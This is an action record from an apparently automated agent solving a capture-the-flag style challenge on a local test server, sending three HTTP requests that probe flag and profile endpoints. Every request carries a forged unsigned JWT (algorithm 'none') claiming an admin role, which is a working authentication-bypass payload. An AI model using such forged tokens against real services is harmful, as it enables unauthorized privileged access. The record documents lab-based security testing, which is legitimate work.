# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"api_gettheflag","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/api/gettheflag"},"reason":"探测 API 前缀的 flag 端点","tool_name":"do_http_request"},{"identifier":"raw_gettheflag","params":{"body":"query=flag","headers":{"Content-Type":"application/x-www-form-urlencoded","Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"reason":"POST /gettheflag 带参数探测","tool_name":"do_http_request"},{"identifier":"profile_raw_full","params":{"headers":{"Accept":"application/json","Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/profile"},"reason":"带 Accept: application/json 访问 /profile 探测 JSON 视图","tool_name":"do_http_request"}],"identifier":"gettheflag_endpoint_variants"}
```

